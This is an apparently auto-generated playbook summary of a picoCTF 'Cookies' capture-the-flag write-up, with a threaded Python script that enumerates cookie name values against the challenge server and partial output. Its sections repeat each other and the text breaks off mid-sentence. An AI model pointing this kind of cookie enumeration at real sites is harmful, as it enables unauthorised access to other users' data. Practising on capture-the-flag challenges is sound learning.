# Cookies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BEC0CFA2DF6207AD`
> Repository: siunam321/CTF-Writeups
> Original path: picoGym/Web-Exploitation/Cookies/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoGym/Web-Exploitation/Cookies/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this picoGym challenge, you'll learn: Exploiting IDOR (Insecure Direct Object Reference)! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this picoGym challenge, you'll learn: Exploiting IDOR (Insecure Direct Object Reference)! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Cookies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag

## Tools

burpsuite, python

## Phases

### flag_recovery: Find the flag

Home page: View source page: In here, we see there's a "Home" link, which points to endpoint /reset. Then, we see a HTML comment, which says green = success, blue = info, yellow = warning, red = danger. After that, we see there's a form. When we clicked the "Search" button, it'll send a POST request to /search, with parameter name. Burp Suite HTTP history: When we visit the web application first time, it'll redirect us to /, and set a new cookie called name, with value -1. Let's try to search a

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
from bs4 import BeautifulSoup

class Requester:
    def __init__(self, URL):
        self.URL = URL

    def sendRequest(self, name):
        header = {
            'Cookie': f'name={name}'
        }

        requestResult = requests.get(self.URL, headers=header)
        soup = BeautifulSoup(requestResult.text, 'html.parser')
        cookieContent = soup.find(class_='jumbotron').get_text().strip()
        
        if 'That is a cookie!' in requestResult.text:
            print(f'[+] Found valid name: {name}, response: {cookieContent}')
        else:
            print(f'[+] Maybe invalid name?: {name}, response: {cookieContent}')

def main():
    URL = 'http://mercury.picoctf.net:21485/check'
    requester = Requester(URL)

    for name in range(50):
        print(f'[*] Trying: {name}', end='\r')
        thread = Thread(target=requester.sendRequest, args=(name,))
        thread.start()
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** Home
[...]

    
        
            
        
    
    
        
            
        
    

[...]
...
┌[siunam♥earth]-(~/ctf/picoGym/Web-Exploitation)-[2023.03.03|17:42:17(HKT)]
└> python3 cookies_enumerate_name.py
[+] Found valid name: 0, response: I love snickerdoodle cookies!
[+] Found valid name: 1, response: I love chocolate chip cookies!
[+] Found valid name: 2, response: I love oatmeal raisin cookies!
[+] Found valid name: 3, response: I love gingersnap cookies!
[+] Found valid name: 4, response: I love shortbread cookies!
[+] Found valid name: 5, response: I love peanut butter cookies!
[+] Found valid name: 6, response: I love whoopie pie cookies!
[+] Found valid n

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `picoGym/Web-Exploitation/Cookies/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoGym/Web-Exploitation/Cookies/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
